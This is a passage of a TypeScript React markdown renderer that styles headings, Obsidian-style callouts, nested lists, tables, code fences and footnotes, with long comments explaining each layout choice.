 * Three ranks because this renders inside a chat turn or a card whose own title
 * is already a heading, so the levels an author writes are a relative outline
 * rather than a place in the page's — hence h3 downwards. `#` and `##` share
 * h3 so that a note opening at `##`, which is most of them, does not skip a
 * level under the title above it.
 *
 * Four sizes because a note is an outline somebody wrote and six levels drawn
 * at two near-body classes is a flat wall. Rank and size are allowed to
 * disagree: the rank is the note's place in *this page*, the size is the
 * author's own hierarchy, and only one of the two has to be clamped. `#` and
 * `##` differ by weight, everything below them by size — 15 / 13 / 12 on the
 * app's scale — because hierarchy here is said with size, weight and
 * whitespace, never with a colour or a second border.
 *
 * The top margin carries the rest. A heading has to group with what is under
 * it, and the gap *below* one is not the heading's to set: adjacent margins
 * collapse, so a following paragraph's own `mt-2.5` wins whatever `mb` is
 * written here. The space above is therefore what says "new section" — 28 / 24
 * / 20 / 20 against the 10 a paragraph or a list contributes below and the 12 a
 * table, a fence or a callout does.
 */
const HEADING_CLASS: Record<1 | 2 | 3 | 4, string> = {
  1: "mt-7 mb-1 text-md font-bold tracking-tight text-ink",
  2: "mt-6 mb-1 text-md font-semibold tracking-tight text-ink",
  3: "mt-5 mb-1 text-sm font-semibold text-ink",
  4: "mt-5 mb-1 text-xs font-semibold text-ink",
};

/** `#####` and `######` are the same step as `####`; nothing draws six. */
function headingStep(level: number): 1 | 2 | 3 | 4 {
  if (level <= 1) return 1;
  if (level === 2) return 2;
  if (level === 3) return 3;
  return 4;
}

const LIST_CLASS: Record<"top" | "nested", string> = {
  top: "my-2.5 flex list-none flex-col gap-1",
  nested: "mt-1 flex list-none flex-col gap-1",
};

type CalloutTone = "accent" | "ok" | "warn" | "danger" | "neutral";

/**
 * Obsidian's callout vocabulary, folded onto this app's four tones plus a
 * neutral one. The aliases are Obsidian's own — `tldr` and `summary` are the
 * same callout as `abstract` — and an unrecognised type falls back to the note
 * treatment for the same reason Obsidian does: a typo should read as a callout
 * somebody wrote, not as an error this app invented.
 */
const CALLOUT_TONE: Record<string, CalloutTone> = {
  note: "accent",
  info: "accent",
  todo: "accent",
  abstract: "accent",
  summary: "accent",
  tldr: "accent",
  tip: "accent",
  hint: "accent",
  important: "accent",
  example: "accent",
  success: "ok",
  check: "ok",
  done: "ok",
  question: "warn",
  help: "warn",
  faq: "warn",
  warning: "warn",
  caution: "warn",
  attention: "warn",
  failure: "danger",
  fail: "danger",
  missing: "danger",
  danger: "danger",
  error: "danger",
  bug: "danger",
  quote: "neutral",
  cite: "neutral",
};

const CALLOUT_BOX: Record<CalloutTone, string> = {
  accent: "border-accent-line bg-accent/8",
  ok: "border-ok-line bg-ok/8",
  warn: "border-warn-line bg-warn/8",
  danger: "border-danger-line bg-danger/8",
  neutral: "border-line bg-inset",
};

const CALLOUT_TITLE: Record<CalloutTone, string> = {
  accent: "text-accent",
  ok: "text-ok",
  warn: "text-warn",
  danger: "text-danger",
  neutral: "text-ink-muted",
};

const CALLOUT_SHELL = "my-3 rounded-sm border px-3 py-2.5";

/** A list item, plus whatever hung under it. */
type ListNode = { item: ItemBlock; children: ListNode[] };

/**
 * A flat run of items, by the depth each one recorded.
 *
 * Recursive rather than one level deep: a note is an outline somebody wrote,
 * and flattening its third level puts a sub-point beside the point it belongs
 * to. A run that opens indented has nothing to hang under, so it is the level.
 */
function nest(items: ItemBlock[], depth: number): ListNode[] {
  const out: ListNode[] = [];
  for (let i = 0; i < items.length; i += 1) {
    if (items[i].depth > depth && out.length > 0) {
      let j = i;
      while (j < items.length && items[j].depth > depth) j += 1;
      out[out.length - 1].children = nest(items.slice(i, j), depth + 1);
      i = j - 1;
      continue;
    }
    out.push({ item: items[i], children: [] });
  }
  return out;
}

function List({
  nodes,
  keyBase,
  ctx,
  nested = false,
}: {
  nodes: ListNode[];
  keyBase: string;
  ctx: Ctx;
  nested?: boolean;
}) {
  const Tag = nodes[0].item.ordered ? "ol" : "ul";
  return (
    // `role="list"` because `list-none` is what strips list semantics in Safari,
    // and the marker column is drawn rather than generated — a wrapped item has
    // to hang, and a two-digit number has to align with a one-digit one.
    <Tag
      role="list"
      className={nested ? LIST_CLASS.nested : cls(LIST_CLASS.top, ctx.measure)}
    >
      {nodes.map((node, i) => {
        const id = `${keyBase}:${i}`;
        return (
          <li key={id} className="flex gap-2">
            {node.item.task === undefined ? (
              <span aria-hidden="true" className="w-4 shrink-0 text-right tabular-nums text-ink-muted">
                {node.item.marker}
              </span>
            ) : (
              // A real checkbox rather than a glyph, so the state is announced
              // rather than drawn. Disabled because this renderer cannot write
              // the file back: a box that answers the pointer and changes
              // nothing on disk is worse than one that says it is not yours.
              <span className="flex w-4 shrink-0 justify-end pt-0.5">
                <input
                  type="checkbox"
                  checked={node.item.task}
                  readOnly
                  disabled
                  aria-label={node.item.task ? "Done" : "Not done"}
                  className="size-3.5 accent-tint"
                />
              </span>
            )}
            <div className="min-w-0 flex-1">
              {inlineLines(node.item.text, id, ctx)}
              {node.children.length > 0 && (
                <List nodes={node.children} keyBase={`${id}:sub`} ctx={ctx} nested />
              )}
            </div>
          </li>
        );
      })}
    </Tag>
  );
}

function titleCase(word: string): string {
  return word.charAt(0).toUpperCase() + word.slice(1);
}

function Callout({ block, keyBase, ctx }: { block: QuoteBlock; keyBase: string; ctx: Ctx }) {
  const type = block.callout ?? "note";
  const tone = CALLOUT_TONE[type] ?? "accent";
  const title = (
    <span className={`font-semibold ${CALLOUT_TITLE[tone]}`}>
      {block.title ? inline(block.title, `${keyBase}:t`, ctx) : titleCase(type)}
    </span>
  );
  const body = (gap: string) =>
    block.body.trim() ? (
      // The first and last block give up their outer margin so the box's own
      // padding is the whole of the gap — a caller's class cancelling a
      // component's spacing is the failure this avoids by not writing one.
      <div className={`${gap} [&>:first-child]:mt-0 [&>:last-child]:mb-0`}>
        {/* Whatever is inside this one may not fold — see `Ctx.canFold`. */}
        {render(blocksOf(block.body), `${keyBase}:b`, { ...ctx, canFold: false, measure: "" })}
      </div>
    ) : null;

  // `+`/`-` is the author saying this one folds, and a fold in a note is their
  // decision rather than this app's — which is the one case the "hiding is the
  // last move" rule does not get to overrule. Only where a fold is theirs to
  // make, though: `canFold` is what keeps this out of a disclosure it is
  // already inside.
  if (block.fold && ctx.canFold) {
    return (
      <Disclosure
        summary={title}
        defaultOpen={block.fold === "open"}
        className={cls(CALLOUT_SHELL, CALLOUT_BOX[tone], ctx.measure)}
      >
        {body("mt-1.5")}
      </Disclosure>
    );
  }
  return (
    <div className={cls(CALLOUT_SHELL, CALLOUT_BOX[tone], ctx.measure)}>
      <p className={block.body.trim() ? "mb-1.5" : ""}>{title}</p>
      {body("")}
    </div>
  );
}

function MarkdownTable({ block, keyBase, ctx }: { block: TableBlock; keyBase: string; ctx: Ctx }) {
  // Rendered once and used twice — as the column head and as every cell's
  // stacked label. The label is the *only* thing naming a value below the
  // breakpoint, so handing `Td` the raw string there put `**bold**` and
  // `[[wikilinks]]` on the phone in a table that reads correctly on the
  // desktop: 621 of the vault's 785 notes carry a table, and the ones whose
  // heads are written in markdown were showing it.
  const heads = block.head.map((cell, c) => inline(cell, `${keyBase}:h:${c}`, ctx));

  return (
    <div className="my-3">
      <TableWrap>
        {/*
          `stack` with the column head as each cell's `label`: below the
          breakpoint the heads come off the screen, and a note's table is
          exactly the case that rule was written for — the reader has no idea
          what the app's columns are, because they are not the app's.
        */}
        <Table stack>
          <THead>
            <Tr>
              {heads.map((head, c) => (
                <Th key={c} num={block.align[c] === "right"}>
                  {head}
                </Th>
              ))}
            </Tr>
          </THead>
          <TBody>
            {block.rows.map((row, r) => (
              <Tr key={r}>
                {row.map((cell, c) => (
                  <Td
                    key={c}
                    num={block.align[c] === "right"}
                    label={block.head[c] ? heads[c] : undefined}
                  >
                    {/*
                      Centring goes on a wrapper rather than the cell's own
                      class: two `text-align` utilities on one element resolve
                      by stylesheet order, so `Td`'s would win or lose by where
                      Tailwind happened to emit it.
                    */}
                    {block.align[c] === "center" ? (
                      <span className="block text-center">
                        {inline(cell, `${keyBase}:${r}:${c}`, ctx)}
                      </span>
                    ) : (
                      inline(cell, `${keyBase}:${r}:${c}`, ctx)
                    )}
                  </Td>
                ))}
              </Tr>
            ))}
          </TBody>
        </Table>
      </TableWrap>
    </div>
  );
}

function leaf(block: Exclude<Block, ItemBlock>, key: string, ctx: Ctx): ReactNode {
  // A blank line is spacing, and spacing is what the margins below already say.
  if (block.kind === "gap") return null;
  // Collected and drawn once at the end — see `render`.
  if (block.kind === "footnote") return null;
  if (block.kind === "rule") {
    return <hr key={key} className={cls("my-4 border-0 border-t border-line", ctx.measure)} />;
  }
  if (block.kind === "code") {
    return (
      // No measure: a fence is the one block whose line lengths the author
      // chose, so it keeps the whole column and scrolls sideways in its own box
      // rather than being folded to the width of the prose.
      <div key={key} className="my-3 overflow-hidden rounded-sm border border-line bg-inset">
        {block.lang && (
          // The info string, drawn rather than dropped: on a note it is often
          // the only thing saying what the block is (`dataview`, `mermaid`),
          // and this renders neither.
          <div className="border-b border-line px-3 py-1 font-mono text-[0.85em] text-ink-muted">
            {block.lang}
          </div>
        )}
        {/*
          `em` and not `text-xs`: an inline `` `path` `` is 0.9em, so with the
          block on an absolute step the two drifted apart whenever the base
          moved, and a fenced line came out larger than the same characters
          quoted in the sentence above it. One relationship, stated once.
        */}
        <pre className="overflow-x-auto p-3 font-mono text-[0.9em] leading-relaxed text-ink">
          <code>{block.text}</code>
        </pre>
      </div>
    );
  }
  if (block.kind === "heading") {
    const Tag = block.level <= 2 ? "h3" : block.level === 3 ? "h4" : "h5";
    return (
      <Tag key={key} className={cls(HEADING_CLASS[headingStep(block.level)], ctx.measure)}>
        {inline(block.text, key, ctx)}
      </Tag>
    );
  }
  if (block.kind === "table") {
    // No measure: a note's table is the author's columns, and 621 of the one
    // measured vault's 785 notes carry one.
    return <MarkdownTable key={key} block={block} keyBase={key} ctx={ctx} />;
  }
  if (block.kind === "quote") {
    if (block.callout) return <Callout key={key} block={block} keyBase={key} ctx={ctx} />;
    return (
      // Body colour, with the rule carrying the emphasis — which is what
      // Obsidian draws and what a quote is: somebody else's sentence, not a
      // disabled one. Muting the text made a quoted paragraph read as
      // unavailable, and it is often the most-cited thing on the page.
      <blockquote
        key={key}
        className={cls("my-3 border-l-2 border-line-strong pl-3", ctx.measure)}
      >
        {render(blocksOf(block.body), `${key}:q`, { ...ctx, measure: "" })}
      </blockquote>
    );
  }
  return (
    <p key={key} className={cls("my-2.5", isFigure(block.text, ctx.origin) ? "" : ctx.measure)}>
      {inlineLines(block.text, key, ctx)}
    </p>
  );
}

function Footnotes({ notes, keyBase, ctx }: { notes: FootnoteBlock[]; keyBase: string; ctx: Ctx }) {
  return (
    // A `<div>` and not a `<section>`: the legacy layer still carries
    // `section + section { margin-top: 24px }`, which would push this down by a
    // figure nobody chose.
    //
    // `leading-normal` is stated rather than inherited: an arbitrary `text-[…]`
    // carries no line height of its own, so trading `text-xs` for a relative
    // step would otherwise have handed footnotes the root's `leading-relaxed`
    // too, moving two things where one was meant.
    <div
      className={cls(
        "mt-5 border-t border-line pt-2 text-[0.9em] leading-normal text-ink-muted",
        ctx.measure,
      )}
    >
      <ol role="list" className="flex list-none flex-col gap-1">
        {notes.map((note, i) => (
          // `scroll-mt-4` because this is where a reference lands, and a note
          // flush against the top edge of the pane's scroller reads as the top
          // of the document rather than as the thing that was jumped to. Four
          // and not the toolbar's height: the toolbar is a sibling *above*
          // `<main>` rather than sticky over it, so nothing here is ever under
          // it — `settings/page.tsx` picked the same figure for the same
          // reason.
          <li
            key={`${keyBase}:${i}`}
            id={anchorId(ctx.ids, note.id)}
            className="flex scroll-mt-4 gap-2"
          >
            <span aria-hidden="true" className="shrink-0 tabular-nums">
              {ctx.footnotes.get(note.id) ?? i + 1}.
            </span>
            <div className="min-w-0 flex-1">
              {inlineLines(note.text, `${keyBase}:${i}`, ctx)}
            </div>
          </li>
        ))}
      </ol>
    </div>
  );
}

/**
 * Consecutive items become one list. A blank line between two items does not
 * end it — that is a loose list, not two lists — but a change of marker kind
 * does, so a numbered sequence is never announced as an unordered pile.
 *
 * Consecutive text lines become one paragraph rather than one each, and
 * footnote definitions are pulled out wherever they were written and drawn
 * together at the end, which is where a reader looks for them.
 */
function render(blocks: Block[], keyBase: string, ctx: Ctx): ReactNode[] {
  const out: ReactNode[] = [];
  const notes: FootnoteBlock[] = [];
  let i = 0;

  while (i < blocks.length) {
    const block = blocks[i];
    const key = `${keyBase}:${i}`;

    if (block.kind === "footnote") {
      notes.push(block);
      i += 1;
      continue;
    }

    if (block.kind === "text") {
      const lines: string[] = [];
      let j = i;
      for (; j < blocks.length; j += 1) {
        const next = blocks[j];
        if (next.kind !== "text") break;
        lines.push(next.text);
      }
      const text = lines.join("\n");
      out.push(
        <p key={key} className={cls("my-2.5", isFigure(text, ctx.origin) ? "" : ctx.measure)}>
          {inlineLines(text, key, ctx)}
        </p>,
      );
      i = j;
      continue;
    }

    if (block.kind !== "item") {
      out.push(leaf(block, key, ctx));
      i += 1;
      continue;
    }

    const items: ItemBlock[] = [];
    let j = i;
    while (j < blocks.length) {
      const next = blocks[j];
      if (next.kind === "item") {
        if (items.length > 0 && next.depth === 0 && next.ordered !== items[0].ordered) break;
        items.push(next);
        j += 1;
        continue;
      }
      if (next.kind === "gap") {
        let k = j;
        while (k < blocks.length && blocks[k].kind === "gap") k += 1;
        if (k < blocks.length && blocks[k].kind === "item") {
          j = k;
          continue;
        }
      }
      break;
    }
    out.push(<List key={key} nodes={nest(items, 0)} keyBase={key} ctx={ctx} />);
    i = j;
  }

  if (notes.length > 0) {
    out.push(<Footnotes key={`${keyBase}:fn`} notes={notes} keyBase={`${keyBase}:fn`} ctx={ctx} />);
  }
  return out;
}

// A page's origin does not change while it is open, so there is nothing to
// subscribe to. The server has no page and so no origin, which draws a
// same-origin image as its link there; hydration then swaps the image in
// without a mismatch, which reading `window` during render would not.
const subscribeToNothing = () => () => {};
const pageOrigin = () => window.location.origin;
const noOrigin = () => null;

export function Markdown({
  text,
  resolveWikilink,
}: {
  text: string;
  /**
   * A vault to resolve `[[wikilinks]]` against, and the switch on the two
   * extensions that only mean something inside one — a `#tag` is a chip in a
   * note and a word in a report.
   *
   * Optional, and absent everywhere this renderer draws model-written text: a
   * work cycle's report is not a note and has no vault behind it, so a `[[…]]`
   * there stays exactly the text the model wrote rather than becoming a link to
   * somewhere or a warning about nowhere.
   */
  resolveWikilink?: (link: Wikilink) => WikilinkResolution;
}) {
  const ids = useId().replace(/[^A-Za-z0-9]/g, "");
  const origin = useSyncExternalStore(subscribeToNothing, pageOrigin, noOrigin);
  const blocks = blocksOf(text);
  // Numbered where they were defined, not where they were first cited: that is
  // what Obsidian draws, and a list whose numbers run 2, 1, 3 down the page
  // reads as the list itself being out of order.
  const footnotes = new Map(
    blocks
      .filter((block): block is FootnoteBlock => block.kind === "footnote")
      .map((block, i) => [block.id, i + 1] as const),
  );

  return (
    // The first and last block lose their outer margin so this composes into a
    // chat turn or a card without adding a gap nobody asked for. Block layout,
    // not flex, so adjacent paragraph margins collapse to one gap rather than
    // stacking into two.
    //
    // `anywhere` and not `break-word` below the shell's breakpoint, and only
    // there: a file path or a URL in prose is one unbroken word wider than a
    // 390px column, and only `anywhere` takes it out of the intrinsic minimum
    // too — `break-word` wraps the text and still blows the track out. Above
    // the breakpoint the column is wide enough that nothing needs breaking,
    // and leaving it off is what keeps a wide markdown table scrolling in its
    // own box instead of squeezing its cells.
    <div className="text-sm leading-relaxed text-ink [&>:first-child]:mt-0 [&>:last-child]:mb-0 max-md:[overflow-wrap:anywhere]">
      {render(blocks, "b", {
        resolve: resolveWikilink,
        ids,
        footnotes,
        // The vault is the switch: the knowledge page is the one caller that
        // renders a note, and the only one that does not already sit inside a
        // `Disclosure` of its own.
        canFold: resolveWikilink !== undefined,
        // The same switch, for the same reason one more time. A note is prose
        // somebody chose to write at length and is read; a work cycle's report
        // and a chat turn are a list of what happened and are scanned, and
        // narrowing those four surfaces is not what a measure is for.
        measure: resolveWikilink === undefined ? "" : MEASURE,
        origin,
      })}
    </div>
  );
}
